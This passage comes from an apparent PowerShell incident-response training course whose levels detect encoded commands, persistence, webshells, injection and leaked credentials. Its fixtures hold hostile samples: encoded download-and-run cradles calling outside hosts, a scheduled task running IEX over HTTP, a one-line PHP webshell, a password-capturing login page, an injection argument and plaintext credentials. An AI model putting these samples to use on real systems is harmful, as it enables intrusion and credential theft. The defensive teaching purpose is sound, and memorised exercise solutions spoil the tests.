  {"CimClass": "Win32_Process", "ProcessId": 4410, "Name": "powershell.exe", "CommandLine": "powershell.exe -ExecutionPolicy Bypass -EncodedCommand QQBkAGQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARQB4AGMAbAB1AHMAaQBvAG4AUABhAHQAaAAgAEMAOgBcAFUAcwBlAHIAcwBcAFAAdQBiAGwAaQBjAA=="},
  {"CimClass": "Win32_Process", "ProcessId": 3880, "Name": "explorer.exe", "CommandLine": "C:\\Windows\\Explorer.EXE"},
  {"CimClass": "Win32_Process", "ProcessId": 4120, "Name": "powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA1ADAALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA="},
  {"CimClass": "Win32_Process", "ProcessId": 4500, "Name": "powershell.exe", "CommandLine": "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\backup.ps1"},
  {"CimClass": "Win32_Service", "ProcessId": 812, "Name": "Dnscache", "CommandLine": "C:\\Windows\\system32\\svchost.exe -k NetworkService -E QQBkAGQA"}
]
```

```file /host/ps/Get-CimInstance.json case=shouty
[
  {"CimClass": "Win32_Process", "ProcessId": 5002, "Name": "pwsh.exe", "CommandLine": "pwsh -NonInteractive -E SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4AMgAwAC8AcwB2AGMALgBlAHgAZQAgAC0ATwB1AHQARgBpAGwAZQAgACQAZQBuAHYAOgBUAEUATQBQAFwAcwB2AGMALgBlAHgAZQA="},
  {"CimClass": "Win32_Process", "ProcessId": 5001, "Name": "powershell.exe", "CommandLine": "POWERSHELL.EXE -NoP -ENCODEDCOMMAND dwBoAG8AYQBtAGkAIAAvAGEAbABsAA=="}
]
```

## starter

```powershell starter
Get-CimInstance Win32_Process | ForEach-Object { "$($_.ProcessId) $($_.CommandLine)" }
```

## solution

```powershell solution
Get-CimInstance Win32_Process |
    Sort-Object ProcessId |
    ForEach-Object {
        if ($_.CommandLine -match "\s-(e|enc|encodedcommand)\s+([A-Za-z0-9+/=]+)") {
            $bytes = [Convert]::FromBase64String($Matches[2])
            "PID $($_.ProcessId): $([Text.Encoding]::Unicode.GetString($bytes))"
        }
    }
```

## hints

- `-match` fills the automatic `$Matches` table; `$Matches[2]` is the second capture group.
- `\s-(e|enc|encodedcommand)\s+` requires a space after the flag, so `-ExecutionPolicy` does not count. `-match` already ignores case.
- `[Convert]::FromBase64String($b64)` gives bytes; `[Text.Encoding]::Unicode.GetString($bytes)` turns UTF-16LE bytes into text.
- `Get-CimInstance Win32_Process` returns only processes, so the service entry is never seen.

## debrief

Script block logging (event 4104) records the decoded script automatically, which is why defenders turn it on and attackers try to turn it off. Without it, the command line is often all you have.

## check

- case main: The process list
- case shouty: Short flags and capitals

@@@ level ps-14
title: Run keys
act: 3
concepts: Get-ItemProperty, PSObject.Properties, Remove-ItemProperty
read: ps-registry, windows-persistence

## brief

The registry **Run** keys start programs at every logon, which makes them the most common persistence spot on Windows. Review both keys in `$keys`. For each value, in the order listed:

- flag it when the command runs from `C:\Users\Public\`, a `\AppData\Local\Temp\` folder or `C:\ProgramData\`, or contains `-enc ` or `-w hidden`
- print `REMOVED <hive> <name> = <command>` (the hive is `HKLM` or `HKCU`) and delete it with `Remove-ItemProperty`
- leave everything else alone

The checker then lists what is left in both keys.

## files

```file /host/ps/registry.json
{
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "SecurityHealth": "C:\\Windows\\system32\\SecurityHealthSystray.exe",
    "VMwareTools": "\"C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe\" -n vmusr",
    "WindowsUpdateCheck": "C:\\ProgramData\\wupd\\wupd.exe /quiet"
  },
  "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "OneDrive": "\"C:\\Users\\ana\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background",
    "Updater": "C:\\Users\\Public\\updater.exe /silent",
    "WinSvc": "powershell.exe -nop -w hidden -enc SQBFAFgA"
  }
}
```

```file /host/ps/registry.json case=clean
{
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "SecurityHealth": "C:\\Windows\\system32\\SecurityHealthSystray.exe"
  },
  "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "Teams": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart Teams.exe",
    "Helper": "C:\\Users\\ana\\AppData\\Local\\Temp\\helper.exe"
  }
}
```

## starter

```powershell starter
$keys = @(
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
)

foreach ($key in $keys) {
    $values = Get-ItemProperty -Path $key
    $values
}
```

## solution

```powershell solution
$keys = @(
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
)
$bad = '\\Users\\Public\\|\\AppData\\Local\\Temp\\|\\ProgramData\\|-enc |-w hidden'

foreach ($key in $keys) {
    $hive = $key.Split(":")[0]
    $values = Get-ItemProperty -Path $key
    foreach ($entry in $values.PSObject.Properties) {
        if ($entry.Name -like "PS*") { continue }
        if ($entry.Value -match $bad) {
            "REMOVED $hive $($entry.Name) = $($entry.Value)"
            Remove-ItemProperty -Path $key -Name $entry.Name
        }
    }
}
```

```powershell tail
"--- remaining"
foreach ($key in "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run", "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run") {
    (Get-ItemProperty -Path $key).PSObject.Properties |
        Where-Object { $_.Name -notlike "PS*" } |
        ForEach-Object { "$($key.Split(':')[0]) $($_.Name)" }
}
```

## hints

- `Get-ItemProperty` returns one object whose properties are the key's values, plus extras such as `PSPath` and `PSChildName`. Loop over `$values.PSObject.Properties` and skip names that start with `PS`.
- In a regex a backslash must be doubled: `'\\Users\\Public\\'` matches the text `\Users\Public\`. Join alternatives with `|`.
- `Remove-ItemProperty -Path $key -Name $entry.Name` deletes one value.
- The hive is the part of the key before the `:`.

## debrief

Run keys are ATT&CK T1547.001. In a real response you would **export** a value (`reg export`) before deleting it, so you keep the evidence and can undo a mistake, and you would check what the binary is before calling it malicious. Autoruns from Sysinternals shows these and dozens of other start-up locations.

## check

- case main: An infected profile
- case clean: A temp-folder helper

@@@ level ps-15
title: Scheduled tasks
act: 3
concepts: Get-ScheduledTask, nested objects, Disable-ScheduledTask
read: ps-objects, windows-persistence

## brief

Scheduled tasks are the other favourite persistence spot. Each task from `Get-ScheduledTask` has `TaskName`, `TaskPath`, `State` and `Actions`; each action has `Execute` (the program) and `Arguments`.

Flag a task when any of its actions runs a program from `C:\Users\Public\`, `\AppData\Local\Temp\` or `C:\ProgramData\`, or passes `-enc` or `-w hidden` to PowerShell. For each flagged task, in `TaskPath` + `TaskName` order:

- print `DISABLED <TaskPath><TaskName>: <Execute> <Arguments>`
- disable it with `Disable-ScheduledTask`

Leave tasks that are already `Disabled` alone. The checker lists every task's state afterwards.

## files

```file /host/ps/Get-ScheduledTask.json
[
  {"TaskName": "ScheduledDefrag", "TaskPath": "\\Microsoft\\Windows\\Defrag\\", "State": "Ready", "Author": "Microsoft Corporation", "Actions": [{"Execute": "%windir%\\system32\\defrag.exe", "Arguments": "-c -h -o"}]},
  {"TaskName": "OneDrive Standalone Update Task", "TaskPath": "\\", "State": "Ready", "Author": "Microsoft Corporation", "Actions": [{"Execute": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe", "Arguments": ""}]},
  {"TaskName": "GoogleUpdateTaskMachine", "TaskPath": "\\", "State": "Ready", "Author": "deploy", "Actions": [{"Execute": "C:\\ProgramData\\GoogleUpd\\gupdate.exe", "Arguments": "/c"}]},
  {"TaskName": "SystemHealthCheck", "TaskPath": "\\Microsoft\\Windows\\Maintenance\\", "State": "Ready", "Author": "deploy", "Actions": [{"Execute": "C:\\Windows\\System32\\cmd.exe", "Arguments": "/c echo ok"}, {"Execute": "powershell.exe", "Arguments": "-nop -w hidden -c IEX (iwr http://203.0.113.50/a)"}]},
  {"TaskName": "OldDropper", "TaskPath": "\\", "State": "Disabled", "Author": "unknown", "Actions": [{"Execute": "C:\\Users\\Public\\d.exe", "Arguments": ""}]}
]
```

```file /host/ps/Get-ScheduledTask.json case=more
[
  {"TaskName": "Sync", "TaskPath": "\\Kestrel\\", "State": "Running", "Author": "ana", "Actions": [{"Execute": "C:\\Users\\ana\\AppData\\Local\\Temp\\sync.exe", "Arguments": ""}]},
  {"TaskName": "Backup", "TaskPath": "\\Kestrel\\", "State": "Ready", "Author": "svc_backup", "Actions": [{"Execute": "C:\\Program Files\\Backup\\run.exe", "Arguments": "--nightly"}]},
  {"TaskName": "Audit", "TaskPath": "\\Kestrel\\", "State": "Ready", "Author": "svc_backup", "Actions": [{"Execute": "powershell.exe", "Arguments": "-ExecutionPolicy Bypass -ENC dwBoAG8AYQBtAGkA"}]}
]
```

## starter

```powershell starter
Get-ScheduledTask | ForEach-Object {
    "$($_.TaskPath)$($_.TaskName) [$($_.State)]"
    foreach ($action in $_.Actions) { "    $($action.Execute) $($action.Arguments)" }
}
```

## solution

```powershell solution
$bad = '\\Users\\Public\\|\\AppData\\Local\\Temp\\|\\ProgramData\\|-enc\b|-w hidden'

Get-ScheduledTask |
    Where-Object { $_.State -ne "Disabled" } |
    Sort-Object { "$($_.TaskPath)$($_.TaskName)" } |
    ForEach-Object {
        $task = $_
        $hit = $task.Actions | Where-Object { "$($_.Execute) $($_.Arguments)" -match $bad } | Select-Object -First 1
        if ($hit) {
            "DISABLED $($task.TaskPath)$($task.TaskName): $($hit.Execute) $($hit.Arguments)"
            Disable-ScheduledTask -TaskName $task.TaskName -TaskPath $task.TaskPath | Out-Null
        }
    }
```

```powershell tail
"--- states"
Get-ScheduledTask | ForEach-Object { "$($_.TaskPath)$($_.TaskName) $($_.State)" }
```

## hints

- `$task.Actions` is a list; check each action's `"$($_.Execute) $($_.Arguments)"` against one regex and keep the first that matches.
- Sort by a script block: `Sort-Object { "$($_.TaskPath)$($_.TaskName)" }`.
- `-enc\b` matches `-enc` and `-ENC` (`-match` ignores case) but not `-encodedcommandX`... and also not `-Encoded`, which is fine here.
- Print the matching action only, then call `Disable-ScheduledTask -TaskName ... -TaskPath ...`.

## debrief

Disabling rather than deleting keeps the evidence (the task XML, author and timestamps) for the investigation. Note `SystemHealthCheck`: hiding under `\Microsoft\Windows\` with a reassuring name and a harmless first action is a common trick.

## check

- case main: This machine's tasks
- case more: A user's tasks

@@@ level ps-16
title: File integrity
act: 3
concepts: Get-FileHash, Import-Csv, hashtables, Compare
read: ps-hashing, ps-collections

## brief

`baseline.csv` records the SHA-256 hash of every file in `site\` when it was deployed. Compare it with what is there now and report, sorted by file name:

- `MODIFIED name`: the hash changed
- `MISSING name`: in the baseline, gone from disk
- `NEW name`: on disk, not in the baseline

Finish with `N change(s)`, or `No changes` when everything matches.

## files

```file baseline.csv
Name,Hash
index.html,E0EC8B315630362A5E207B65A9485B9CA34C38C5B865FAAB92D4088DE3C0701B
login.php,7CE3801CEB050388B5A5C64C37F40450BEFEBCB598FD0520B8F78A062D8189E4
robots.txt,FD89345AF6ACA5DAB85F2AA6A830E270A362B1FA6B5F19607DDD773A081ED651
style.css,117F85041FB8BB248011E3ADE19C2F8B567E9B4CBAA9CB9E9BB4FB3CABC8367E
```

```file site/index.html
Kestrel Freight - home
```

```file site/login.php
<?php include "auth.php"; file_put_contents("/tmp/.c", $_POST["pass"]); ?>
```

```file site/style.css
body { color: #222; }
```

```file site/up.php
<?php system($_GET["c"]); ?>
```

```file site/login.php case=clean
<?php include "auth.php"; ?>
```

```file site/robots.txt case=clean
User-agent: *
```

```remove site/up.php case=clean
```

## starter

```powershell starter
$baseline = @{}
foreach ($row in Import-Csv baseline.csv) { $baseline[$row.Name] = $row.Hash }

Get-ChildItem site -File | ForEach-Object {
    $hash = (Get-FileHash $_.FullName -Algorithm SHA256).Hash
    "$($_.Name) $hash"
}
```

## solution

```powershell solution
$baseline = @{}
foreach ($row in Import-Csv baseline.csv) { $baseline[$row.Name] = $row.Hash }

$current = @{}
Get-ChildItem site -File | ForEach-Object {
    $current[$_.Name] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash
}

$names = @($baseline.Keys) + @($current.Keys) | Sort-Object -Unique
$changes = 0
foreach ($name in $names) {
    if (-not $current.ContainsKey($name)) { "MISSING $name"; $changes++ }
    elseif (-not $baseline.ContainsKey($name)) { "NEW $name"; $changes++ }
    elseif ($current[$name] -ne $baseline[$name]) { "MODIFIED $name"; $changes++ }
}

if ($changes) { "$changes change(s)" } else { "No changes" }
```

## hints

- Build a second hashtable, `$current`, from `Get-ChildItem site -File` and `Get-FileHash`.
- Combine the names from both tables (`@($a.Keys) + @($b.Keys) | Sort-Object -Unique`) and check each one.
- `.ContainsKey($name)` tells missing from new; `-ne` compares hashes (it ignores case, so upper and lower-case hex compare equal).

## debrief

`up.php` is a one-line webshell, and the modified `login.php` now copies every password to a file: two classic post-exploitation changes that a hash baseline spots instantly. Keep the baseline somewhere the web server cannot write.

## check

- case main: The live site
- case clean: Nothing changed

@@@ level ps-17
title: Invoke-Expression
act: 4
concepts: param(), Invoke-Expression, -LiteralPath, validation
read: ps-functions, vuln-command-injection

## brief

`list-folder.ps1 -Folder NAME` lists a folder for a helpdesk web page. It builds a command as a string and runs it with `Invoke-Expression`, so a "folder" of `reports; Write-Output 'INJECTED: ...' #` runs a second command (the `#` turns the rest of the line into a comment). Press **Run** to see it.

Rewrite it without `Invoke-Expression`:

- if `$Folder` is not an existing folder, print `No such folder: <Folder>` and `exit 1`
- otherwise list its file names with `Get-ChildItem -LiteralPath $Folder -Name`

## files

```file reports/q1.txt
Q1
```

```file reports/q2.txt
Q2
```

```args case=main
-Folder
reports; Write-Output 'INJECTED: this ran as a command' #
```

```args case=normal
-Folder
reports
```

```args case=subexpression
-Folder
$(Write-Output INJECTED)
```

```args case=missing
-Folder
archive
```

## starter

```powershell starter
param([string]$Folder)

$command = "Get-ChildItem -Path $Folder -Name"
Invoke-Expression $command
```

## solution

```powershell solution
param([string]$Folder)

if (-not (Test-Path -LiteralPath $Folder -PathType Container)) {
    Write-Output "No such folder: $Folder"
    exit 1
}
Get-ChildItem -LiteralPath $Folder -Name
```

## hints

- Call the cmdlet directly with the variable as an argument: PowerShell passes `$Folder` as one value and never parses it as code.
- `Test-Path -LiteralPath $Folder -PathType Container` is `$true` only for an existing folder. `-LiteralPath` also stops `*` and `[` being treated as wildcards.
- `exit 1` ends the script with a failure status.

## debrief

`Invoke-Expression` (alias `iex`) on anything built from input is command injection, and it is also the favourite tool of malware download cradles, which is why PSScriptAnalyzer warns about every use (`AvoidUsingInvokeExpression`). Direct calls, splatting (`@params`) and allow-list validation cover every legitimate need.

## check

- case main: An injection attempt
- case normal: A real folder
- case subexpression: A subexpression attempt
- case missing: A folder that does not exist
- forbid /Invoke-Expression|\biex\b/i: Remove Invoke-Expression entirely.

@@@ level ps-18
title: Credential hunt
act: 4
concepts: Get-ChildItem -Recurse, foreach, regex rules
read: ps-regex, vuln-secrets, windows-credentials

## brief

Admin scripts and old Group Policy files are full of passwords. Scan every file under `share\` (recursively) and check each line against these rules, in this order:

| Rule | Looks like |
| --- | --- |
| `plaintext password` | a variable with `pass` in its name assigned a quoted value: `$dbPassword = "..."` |
| `SecureString from plain text` | `ConvertTo-SecureString` with `-AsPlainText` |
| `GPP cpassword` | `cpassword="..."` with a non-empty value |
| `net use credential` | `net use` with `/user:NAME` followed by a password |

Print `name:line: rule` (file name only), sorted by file name, then line, then rule order. End with `N findings`.

## files

```file share/scripts/deploy.ps1
$server = "app01"
$dbPassword = "Winter2025!"
$secure = ConvertTo-SecureString "Winter2025!" -AsPlainText -Force
$cred = Get-Credential -Message "Enter the deploy account"
```

```file share/policies/Groups.xml
<?xml version="1.0" encoding="utf-8"?>
<Groups><User name="LocalAdmin"><Properties action="U" userName="LocalAdmin" cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw" /></User></Groups>
```

```file share/scripts/map-drives.bat
@echo off
net use Z: \\fs01\finance /user:KESTREL\svc_map Summer2024
net use Y: \\fs01\public
```

```file share/README.txt
Never store a password in these scripts; use the vault.
```

```file share/policies/Services.xml case=more
<NTServices><NTService name="Backup"><Properties serviceName="Backup" cpassword="" /></NTService></NTServices>
```

```file share/scripts/sql.ps1 case=more
$SAPASS='Pr0d!Sql#1'; $s = ConvertTo-SecureString $SAPASS -AsPlainText -Force
```

## starter

```powershell starter
$rules = [ordered]@{
    "plaintext password"           = ''
    "SecureString from plain text" = ''
    "GPP cpassword"                = ''
    "net use credential"           = ''
}

foreach ($file in Get-ChildItem share -Recurse -File | Sort-Object Name) {
    $number = 0
    foreach ($line in Get-Content $file.FullName) {
        $number++
        # Test the line against each rule.
    }
}
```

## solution

```powershell solution
$rules = [ordered]@{
    "plaintext password"           = '\$\w*pass\w*\s*=\s*["''][^"'']+["'']'
    "SecureString from plain text" = 'ConvertTo-SecureString.*-AsPlainText'
    "GPP cpassword"                = 'cpassword="[^"]+"'
    "net use credential"           = 'net use .*/user:\S+\s+\S+'
}

$findings = 0
foreach ($file in Get-ChildItem share -Recurse -File | Sort-Object Name) {
    $number = 0
    foreach ($line in Get-Content $file.FullName) {
        $number++
        foreach ($rule in $rules.Keys) {
            if ($line -match $rules[$rule]) {
                "$($file.Name):${number}: $rule"
                $findings++
            }
        }
    }
}
"$findings findings"
```

## hints

- `[ordered]@{ }` keeps the rules in the order written, so the output order is predictable.
- In a single-quoted string, write a literal `'` as `''`. `["'']` in the pattern is a character class of `"` or `'`.
- `-match` ignores case, so `$SAPASS` and `$dbPassword` both match `\$\w*pass\w*`.
- Write `${number}:` in a string so PowerShell does not read `$number:` as a drive-qualified variable.

## debrief

Group Policy Preferences `cpassword` values are encrypted with an AES key Microsoft **published** in 2012 (MS14-025), so anyone who can read SYSVOL can decrypt them; tools such as `Get-GPPPassword` do it in one line. Attackers hunt shares for exactly these four patterns early in an intrusion.

## check

- case main: The file share
- case more: More files

@@@ level ps-19
title: Admin creep
act: 4
concepts: Get-LocalGroupMember, allow-lists, Remove-LocalGroupMember
read: ps-objects, windows-accounts

## brief

Over time, the local **Administrators** group collects people who should not be there. Compare its members with the approved list in `$approved` and remove everyone else. Members are named `DOMAIN\name` (or `COMPUTER\name` for local accounts); compare the **full** name.

For each removal, in the order members are listed, print `REMOVED <name> (<ObjectClass>, <PrincipalSource>)` and call `Remove-LocalGroupMember`. Then print `N removed`. Other groups must not be touched.

## files

```file /host/ps/Get-LocalGroupMember.json
[
  {"Group": "Administrators", "Name": "WS-042\\Administrator", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "KESTREL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "KESTREL\\helpdesk2", "ObjectClass": "User", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "WS-042\\support", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "KESTREL\\WS-Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Remote Desktop Users", "Name": "KESTREL\\ana", "ObjectClass": "User", "PrincipalSource": "ActiveDirectory"}
]
```

```file /host/ps/Get-LocalGroupMember.json case=lookalike
[
  {"Group": "Administrators", "Name": "WS-042\\Administrator", "ObjectClass": "User", "PrincipalSource": "Local"},
  {"Group": "Administrators", "Name": "EVIL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"},
  {"Group": "Administrators", "Name": "KESTREL\\Domain Admins", "ObjectClass": "Group", "PrincipalSource": "ActiveDirectory"}
]
```

## starter

```powershell starter
$approved = @("WS-042\Administrator", "KESTREL\Domain Admins", "KESTREL\WS-Admins")

Get-LocalGroupMember -Group Administrators
```

## solution

```powershell solution
$approved = @("WS-042\Administrator", "KESTREL\Domain Admins", "KESTREL\WS-Admins")

$removed = 0
foreach ($member in Get-LocalGroupMember -Group Administrators) {
    if ($approved -notcontains $member.Name) {
        "REMOVED $($member.Name) ($($member.ObjectClass), $($member.PrincipalSource))"
        Remove-LocalGroupMember -Group Administrators -Member $member.Name
        $removed++
    }
}
"$removed removed"
```

```powershell tail
"--- members now"
Get-LocalGroupMember -Group Administrators | ForEach-Object { $_.Name }
"--- remote desktop users"
Get-LocalGroupMember -Group "Remote Desktop Users" | ForEach-Object { $_.Name }
```

## hints

- `Get-LocalGroupMember -Group Administrators` lists only that group's members.
- `$approved -notcontains $member.Name` is true for anyone not on the list. Comparing only the part after `\` would let `EVIL\Domain Admins` through.
- `Remove-LocalGroupMember -Group Administrators -Member $member.Name` removes one member.

## debrief

Local admin rights are what let an attacker dump credentials and move sideways, so "who is a local admin, and why" is a standing audit question. In a domain this is better enforced centrally (Restricted Groups or LAPS with an empty local Administrators group), with scripts like this one as the safety net.

## check

- case main: The workstation's groups
- case lookalike: A look-alike domain

@@@ level ps-20
title: Lateral movement
act: 4
difficulty: boss
concepts: everything so far
read: ps-events, windows-events, windows-accounts, windows-services

## brief

`WS-042` raised a late-night alert. Build the incident timeline from the event logs and contain it.

1. **Attacker**: the source address with the most failed logons (4625). Print `Attacker: <ip> (<n> failed logons)`.
2. **Timeline**, oldest first, from that point on:
   - 4624 logons **from the attacker's address**: `HH:mm:ss 4624 logon type <type> as <account>`
   - 4720 account created: `HH:mm:ss 4720 account created: <name>`
   - 4732 member added to a group: `HH:mm:ss 4732 <member> added to <group>`
   - 7045 service installed (System log): `HH:mm:ss 7045 service installed: <name> (<path>)`
3. **Containment**: disable every account created (4720) with `Disable-LocalUser`, and for every service installed (7045) run `Stop-Service` and `Set-Service -StartupType Disabled`. Print `Disabled account <name>` and `Stopped service <name>` as you go, after the timeline, accounts first.

If the attacker never logged on, print `No successful logon from the attacker` instead of the timeline and contain nothing.

Times come from `TimeCreated` (UTC). `Get-WinEvent` returns events **newest first**. The starter includes `Get-EventField`, which returns every value written after a label in an event's message.

## files

```file /host/ps/Get-WinEvent.json
[
  {"TimeCreated": "2025-03-14T02:44:10Z", "Id": 7045, "LogName": "System", "ProviderName": "Service Control Manager", "Level": 4, "LevelDisplayName": "Information", "Message": "A service was installed in the system.\n\nService Name:  WinUpdateSvc\nService File Name:  C:\\ProgramData\\wupd\\wupd.exe\nService Type:  user mode service\nService Start Type:  auto start\nService Account:  LocalSystem"},
  {"TimeCreated": "2025-03-14T02:43:05Z", "Id": 4732, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A member was added to a security-enabled local group.\n\nSubject:\n\tAccount Name:\t\tdeploy\n\nMember:\n\tAccount Name:\t\tsvc_update\n\nGroup:\n\tGroup Name:\t\tAdministrators"},
  {"TimeCreated": "2025-03-14T02:43:02Z", "Id": 4720, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A user account was created.\n\nSubject:\n\tAccount Name:\t\tdeploy\n\nNew Account:\n\tAccount Name:\t\tsvc_update"},
  {"TimeCreated": "2025-03-14T02:41:30Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Information:\n\tLogon Type:\t\t3\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t10.0.4.20"},
  {"TimeCreated": "2025-03-14T02:41:17Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Information:\n\tLogon Type:\t\t10\n\nNew Logon:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:40:58Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:39:44Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:38:02Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.23"},
  {"TimeCreated": "2025-03-14T02:36:30Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:35:12Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:30:01Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.77"},
  {"TimeCreated": "2025-03-14T02:20:00Z", "Id": 4720, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A user account was created.\n\nSubject:\n\tAccount Name:\t\tjlee\n\nNew Account:\n\tAccount Name:\t\tintern01"}
]
```

```file /host/ps/Get-LocalUser.json
[
  {"Name": "Administrator", "Enabled": false, "Description": "Built-in account for administering the computer/domain"},
  {"Name": "deploy", "Enabled": true, "Description": "Deployment account"},
  {"Name": "intern01", "Enabled": true, "Description": "Summer intern"},
  {"Name": "svc_update", "Enabled": true, "Description": ""}
]
```

```file /host/ps/Get-Service.json
[
  {"Name": "Spooler", "DisplayName": "Print Spooler", "Status": "Running", "StartType": "Automatic"},
  {"Name": "WinUpdateSvc", "DisplayName": "WinUpdateSvc", "Status": "Running", "StartType": "Automatic"}
]
```

```file /host/ps/Get-WinEvent.json case=repelled
[
  {"TimeCreated": "2025-03-15T01:02:05Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nLogon Information:\n\tLogon Type:\t\t2\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t-"},
  {"TimeCreated": "2025-03-15T01:00:09Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\troot\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.99"},
  {"TimeCreated": "2025-03-15T01:00:05Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.99"}
]
```

## starter

```powershell starter
function Get-EventField {
    param($Record, [string]$Label)
    [regex]::Matches($Record.Message, "${Label}:\s+([^\r\n]+)") | ForEach-Object { $_.Groups[1].Value.Trim() }
}

$security = Get-WinEvent -FilterHashtable @{ LogName = "Security" }
$system = Get-WinEvent -FilterHashtable @{ LogName = "System" } -ErrorAction SilentlyContinue

# 1. Who failed the most? (Get-EventField $e "Source Network Address")
# 2. Build the timeline from the attacker's first successful logon.
# 3. Contain.
```

## solution

```powershell solution
function Get-EventField {
    param($Record, [string]$Label)
    [regex]::Matches($Record.Message, "${Label}:\s+([^\r\n]+)") | ForEach-Object { $_.Groups[1].Value.Trim() }
}

